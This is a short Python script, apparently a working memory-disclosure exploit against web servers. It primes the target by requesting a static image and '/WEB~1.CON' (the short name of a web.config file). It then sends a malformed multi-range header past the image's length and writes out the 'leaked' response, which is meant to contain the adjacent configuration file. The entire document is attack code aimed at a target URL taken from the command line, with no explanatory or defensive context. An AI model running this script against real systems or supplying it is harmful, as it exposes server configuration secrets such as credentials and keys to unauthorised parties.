import sys
import httpx


def read_adjacent_config(origin):
    resource = origin.rstrip("/") + "/assets/logo.png"
    with httpx.Client(http2=False) as client:
        first = client.get(resource)
        size = len(first.content)
        client.get(resource)
        client.get(origin + "/WEB~1.CON")
        client.get(origin + "/WEB~1.CON")
        leaked = client.get(resource, headers={"Range": f"bytes={size}-,12288-"})
        return leaked.content


if __name__ == "__main__":
    sys.stdout.buffer.write(read_adjacent_config(sys.argv[1]))
